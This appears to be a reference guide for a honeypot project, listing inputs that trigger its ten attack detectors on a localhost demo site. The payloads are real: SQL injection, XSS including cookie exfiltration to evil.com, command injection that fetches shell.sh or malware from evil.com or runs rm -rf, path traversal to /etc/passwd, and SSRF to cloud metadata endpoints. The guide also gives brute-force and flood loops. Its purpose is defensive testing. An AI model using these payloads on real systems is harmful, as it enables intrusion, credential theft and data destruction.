# Attack Triggers Reference

Complete list of commands, payloads, and actions that trigger each of the 10 attack categories in Helios Honeypot, organized by **where to input them** on the website.

> Detection is **case-insensitive**. All patterns below work in any mix of upper/lowercase.

---

## Input Locations on the Helios Website

| Page | URL | Input Method |
|------|-----|-------------|
| **Search** | http://localhost:8080/search | Text field → click Search |
| **Login** | http://localhost:8080/account/login | Username + Password fields → click Login |
| **Support** | http://localhost:8080/support | Model + Message fields + File upload → click Submit |
| **URL Checker** | http://localhost:8080/tools | URL field → click Check |
| **Contact** | http://localhost:8080/contact | Name + Email + Message fields → click Send |
| **Any page** | http://localhost:8080/* | URL bar (path/query), curl, or browser dev tools |

---

## 1. SQL Injection (SQLI)

**Where:** Search box, Login fields, Contact form, or any text input

**Safe demo marker:**
```
SQLI_TEST
```

**Real-world payloads (type any of these):**

| Payload | Technique |
|---------|-----------|
| `' OR 1=1 --` | Classic authentication bypass |
| `' OR '1'='1` | String-based bypass |
| `' UNION SELECT 1,2,3 --` | Union-based data extraction |
| `' UNION ALL SELECT username,password FROM users --` | Union column extraction |
| `'; DROP TABLE users --` | Destructive stacked query |
| `'; DROP DATABASE test --` | Database destruction |
| `' OR 1=1; INSERT INTO admin VALUES('hacker','pass') --` | Stacked insert |
| `' WAITFOR DELAY '0:0:5' --` | Time-based blind SQLi (MSSQL) |
| `' OR SLEEP(5) --` | Time-based blind SQLi (MySQL) |
| `' OR PG_SLEEP(5) --` | Time-based blind SQLi (PostgreSQL) |
| `' OR BENCHMARK(10000000,SHA1('test')) --` | CPU-based blind SQLi |
| `1' ORDER BY 1 --` | Column count enumeration |
| `' HAVING 1=1 --` | Error-based enumeration |
| `' GROUP BY column_name --` | Group-by injection |
| `' AND 1=1 UNION SELECT NULL,LOAD_FILE('/etc/passwd') --` | File read via SQLi |
| `' INTO OUTFILE '/tmp/shell.php' --` | Write file via SQLi |
| `' AND EXTRACTVALUE(1,CONCAT(0x7e,version())) --` | XML-based extraction |
| `' AND UPDATEXML(1,CONCAT(0x7e,version()),1) --` | XML update extraction |
| `'; EXEC xp_cmdshell('whoami') --` | MSSQL command execution |
| `/**/' OR '1'='1` | Comment-based filter bypass |
| `admin'--` | Login bypass (in username field) |

**Best places to try:** Search box (`/search`), Login username field (`/account/login`)

---

## 2. Cross-Site Scripting (XSS)

**Where:** Search box, Contact form message, Support ticket message, or any text input

**Safe demo marker:**
```
XSS_TEST
```

**Real-world payloads:**

| Payload | Technique |
|---------|-----------|
| `<script>alert('XSS')</script>` | Classic script injection |
| `<script>document.cookie</script>` | Cookie theft |
| `<img src=x onerror=alert(1)>` | Image error handler |
| `<svg onload=alert(1)>` | SVG load handler |
| `<iframe src="javascript:alert(1)">` | Iframe JS execution |
| `<body onload=alert(1)>` | Body load handler |
| `<input onfocus=alert(1) autofocus>` | Autofocus exploit |
| `<marquee onstart=alert(1)>` | Marquee event |
| `<details open ontoggle=alert(1)>` | Details toggle event |
| `<video src=x onerror=alert(1)>` | Video error handler |
| `<object data="javascript:alert(1)">` | Object data URI |
| `<embed src="javascript:alert(1)">` | Embed injection |
| `<a href="javascript:alert(1)">click</a>` | JS in href |
| `<div onmouseover=alert(1)>hover me</div>` | Mouse event |
| `"><script>alert(1)</script>` | Attribute escape + script |
| `' onclick=alert(1) '` | Event injection in attribute |
| `javascript:alert(document.domain)` | JS protocol |
| `<script>eval('al'+'ert(1)')</script>` | Eval-based |
| `<script>window.location='http://evil.com?c='+document.cookie</script>` | Cookie exfiltration |
| `%3Cscript%3Ealert(1)%3C%2Fscript%3E` | URL-encoded |
| `<svg/onload=alert(1)>` | Tag/attribute fusion |

**Best places to try:** Search box (`/search`), Contact message (`/contact`), Support message (`/support`)

---

## 3. Directory Traversal (TRAVERSAL)

**Where:** URL bar (path or query string)

**Safe demo marker:**
```
TRAVERSAL_TEST
```
(Type in search box or add to URL: `?q=TRAVERSAL_TEST`)

**Real-world payloads (enter in browser URL bar):**

| URL | Technique |
|-----|-----------|
| `http://localhost:8080/help?doc=../../../etc/passwd` | Basic path traversal |
| `http://localhost:8080/help?doc=..\..\..\..\windows\system32\config\sam` | Windows backslash |
| `http://localhost:8080/help?doc=%2e%2e/%2e%2e/etc/passwd` | URL-encoded dots |
| `http://localhost:8080/help?doc=..%2f..%2f..%2fetc/passwd` | Encoded forward slashes |
| `http://localhost:8080/help?doc=..%5c..%5c..%5cwindows` | Encoded backslashes |
| `http://localhost:8080/../../../etc/shadow` | Traversal in path |

**Best places to try:** URL bar with `/help?doc=` parameter, or directly in the URL path

---

## 4. Server-Side Request Forgery (SSRF)

**Where:** URL Checker tool (`/tools`), or any text input

**Safe demo marker:**
```
SSRF_TEST
```

**Real-world payloads (type in the URL field on /tools):**

| Payload | Target |
|---------|--------|
| `http://127.0.0.1/admin` | Localhost loopback |
| `http://0.0.0.0:8080/` | All-interfaces loopback |
| `http://[::1]/` | IPv6 loopback |
| `http://localhost/admin` | Localhost hostname |
| `http://169.254.169.254/latest/meta-data/` | AWS metadata endpoint |
| `http://metadata.google.internal/computeMetadata/v1/` | GCP metadata |
| `http://100.100.100.200/` | Alibaba Cloud metadata |
| `http://10.0.0.1/admin` | Private network (class A) |
| `http://192.168.1.1/` | Private network (class C) |
| `http://172.16.0.1/` | Private network (class B) |
| `http://2130706433/` | Decimal IP for 127.0.0.1 |
| `http://0x7f000001/` | Hex IP for 127.0.0.1 |
| `http://internal.local/admin` | Internal DNS suffix |

**Best place to try:** URL Checker page (`/tools`)

---

## 5. OS Command Injection (CMDI)

**Where:** URL Checker tool (`/tools`), Search box, Support form, or any text input

**Safe demo marker:**
```
CMDI_TEST
```

**Real-world payloads:**

| Payload | Technique |
|---------|-----------|
| `http://example.com; whoami` | Semicolon chaining |
| `test; cat /etc/passwd` | File read |
| `; ls -la` | Directory listing |
| `; id` | User identification |
| `; curl http://evil.com/shell.sh` | Download payload |
| `; wget http://evil.com/malware` | Download via wget |
| `; ping -c 4 evil.com` | Network probe |
| `; nslookup evil.com` | DNS lookup |
| `\`whoami\`` | Backtick execution |
| `$(whoami)` | Subshell execution |
| `&& whoami` | AND-chain execution |
| `\|\| whoami` | OR-chain execution |
| `\| base64 /etc/passwd` | Pipe to encode |
| `; rm -rf /tmp/*` | Destructive command |
| `; chmod 777 /tmp/shell` | Permission change |
| `test && curl evil.com` | Chained download |
| `powershell -enc <base64>` | PowerShell encoded command |
| `cmd /c dir` | Windows command |
| `cmd.exe /c net user` | Windows user enum |
| `/bin/sh -c 'whoami'` | Direct shell invocation |
| `/bin/bash -i` | Interactive shell |

**Best places to try:** URL Checker (`/tools`), Search box (`/search`)

---

## 6. Malicious File Upload (UPLOAD)

**Where:** Support ticket file upload (`/support`)

**Safe demo marker:**
Create a text file containing `UPLOAD_TEST` and upload it.

**Real-world triggers (upload files with these names):**

| Filename | Type |
|----------|------|
| `shell.php` | PHP webshell |
| `backdoor.php3` | PHP3 variant |
| `exploit.php5` | PHP5 variant |
| `cmd.phtml` | PHP template |
| `hack.phar` | PHP archive |
| `payload.jsp` | Java Server Page |
| `shell.jspx` | Extended JSP |
| `cmd.asp` | Classic ASP |
| `backdoor.aspx` | ASP.NET |
| `malware.exe` | Windows executable |
| `script.bat` | Batch file |
| `run.cmd` | Command file |
| `exploit.ps1` | PowerShell script |
| `macro.vbs` | VBScript |
| `dropper.sh` | Shell script |
| `deploy.war` | Java web archive |
| `library.dll` | Windows library |
| `module.so` | Linux shared object |
| `webshell.svg` | SVG with embedded script |
| `.htaccess` | Apache config override |

The file content doesn't matter — the **filename extension** triggers detection.

**How to upload:**
1. Go to http://localhost:8080/support
2. Fill in Model and Message (any text)
3. Click "Choose File" and select a file with one of the above extensions
4. Click "Submit Ticket"

---

## 7. Brute Force (BRUTE_FORCE)

**Where:** Login page (`/account/login`)

**No marker needed** — this is behavior-based.

**How to trigger:**
1. Go to http://localhost:8080/account/login
2. Enter any username and password
3. Click Login
4. **Repeat 15 times within 2 minutes**

**Using curl (faster):**
```bash
for i in $(seq 1 16); do
  curl -s -X POST http://localhost:8080/account/login \
    -d "username=admin&password=wrong$i" > /dev/null
done
```

**PowerShell:**
```powershell
1..16 | ForEach-Object {
  Invoke-WebRequest -Uri http://localhost:8080/account/login `
    -Method POST -Body @{username="admin"; password="wrong$_"} `
    -UseBasicParsing | Out-Null
}
```

**Detection threshold:** 15 POST requests to `/account/login` from the same session within a 120-second window.

---

## 8. Automated Scanner Detection (SCANNER)

**Where:** Any page — detected via the User-Agent header

**Safe demo marker (via curl):**
```bash
curl -H "User-Agent: SCANNER_TEST" http://localhost:8080/
```

**Real-world triggers (use any of these as User-Agent):**

| User-Agent | Tool |
|-----------|------|
| `Nikto/2.1.6` | Nikto web scanner |
| `sqlmap/1.5.2` | SQLMap injection tool |
| `Nmap Scripting Engine` | Nmap |
| `masscan/1.3` | Masscan port scanner |
| `Mozilla/5.0 (compatible; Burp Suite)` | Burp Suite proxy |
| `Acunetix-Scanner` | Acunetix |
| `DirBuster-1.0` | DirBuster |
| `gobuster/3.1` | Gobuster |
| `feroxbuster/2.7` | Feroxbuster |
| `ffuf/v1.3` | FFUF fuzzer |
| `wfuzz/2.4` | Wfuzz |
| `Nessus/10.0` | Nessus |
| `OpenVAS` | OpenVAS |
| `Nuclei/2.7` | Nuclei |
| `python-requests/2.28` | Python Requests library |
| `python-urllib3` | Python urllib |
| `curl/7.88.0` | curl command-line |
| `Wget/1.21` | wget downloader |
| `Scrapy/2.7` | Scrapy crawler |

**Example curl commands:**
```bash
curl -H "User-Agent: sqlmap/1.5" http://localhost:8080/
curl -H "User-Agent: Nikto/2.1" http://localhost:8080/products
curl -H "User-Agent: gobuster/3.1" http://localhost:8080/admin
```

---

## 9. Denial of Service (DOS)

**Where:** Any page — detected by request volume per session

**No marker needed** — this is behavior-based.

**How to trigger (send 40+ requests in 10 seconds):**

**Bash:**
```bash
for i in $(seq 1 45); do curl -s http://localhost:8080/ > /dev/null; done
```

**PowerShell:**
```powershell
1..45 | ForEach-Object { Invoke-WebRequest -Uri http://localhost:8080/ -UseBasicParsing | Out-Null }
```

**Python:**
```python
import requests
for _ in range(45):
    requests.get("http://localhost:8080/")
```

**Detection threshold:** 40+ requests from the same session (IP + User-Agent) within a 10-second sliding window.

> ⚠️ Only run against your local instance. Never perform this against remote servers.

---

## 10. Reconnaissance (RECON)

**Where:** Browser URL bar — visit any of these paths

**Paths that trigger detection (visit in browser or curl):**

| Path | What attacker is looking for |
|------|------------------------------|
| `/admin` | Admin panel |
| `/.env` | Environment variables / secrets |
| `/.git` | Git repository exposure |
| `/.git/config` | Git configuration |
| `/wp-login.php` | WordPress login |
| `/wp-admin` | WordPress admin |
| `/wp-config.php` | WordPress database config |
| `/phpmyadmin` | Database management |
| `/phpinfo.php` | PHP configuration disclosure |
| `/actuator` | Spring Boot endpoints |
| `/actuator/env` | Spring Boot environment |
| `/actuator/health` | Spring Boot health check |
| `/swagger` | API documentation |
| `/swagger-ui` | Swagger UI |
| `/api-docs` | API docs |
| `/graphql` | GraphQL endpoint |
| `/.htaccess` | Apache configuration |
| `/.htpasswd` | Apache password file |
| `/web.config` | IIS configuration |
| `/config.php` | PHP config |
| `/config.yml` | YAML config |
| `/config.json` | JSON config |
| `/.aws` | AWS credentials |
| `/.ssh` | SSH keys |
| `/credentials` | Credential files |
| `/.svn` | Subversion repository |
| `/.DS_Store` | macOS directory metadata |
| `/server-status` | Apache server status |
| `/server-info` | Apache server info |
| `/debug` | Debug interface |
| `/console` | Debug console |
| `/backup` | Backup files |
| `/dump.sql` | Database dump |
| `/database.sql` | Database export |
| `/shell` | Web shell |
| `/c99.php` | Known PHP webshell |
| `/r57.php` | Known PHP webshell |
| `/elmah.axd` | .NET error log |

**Example:**
```
http://localhost:8080/.env
http://localhost:8080/.git
http://localhost:8080/wp-login.php
http://localhost:8080/actuator
```

---

## Quick Reference: One Input Per Attack

For fast testing, trigger all 10 categories with minimal actions:

| # | Attack | Action |
|---|--------|--------|
| 1 | SQLI | Search for `' OR 1=1 --` |
| 2 | XSS | Search for `<script>alert(1)</script>` |
| 3 | TRAVERSAL | Visit `http://localhost:8080/help?doc=../../../etc/passwd` |
| 4 | SSRF | Enter `http://169.254.169.254/` in URL Checker |
| 5 | CMDI | Enter `http://example.com; whoami` in URL Checker |
| 6 | UPLOAD | Upload a file named `shell.php` on Support page |
| 7 | BRUTE_FORCE | Submit Login form 15 times in 2 minutes |
| 8 | SCANNER | `curl -H "User-Agent: sqlmap" http://localhost:8080/` |
| 9 | DOS | `for i in $(seq 1 45); do curl -s http://localhost:8080/ > /dev/null; done` |
| 10 | RECON | Visit `http://localhost:8080/.env` |
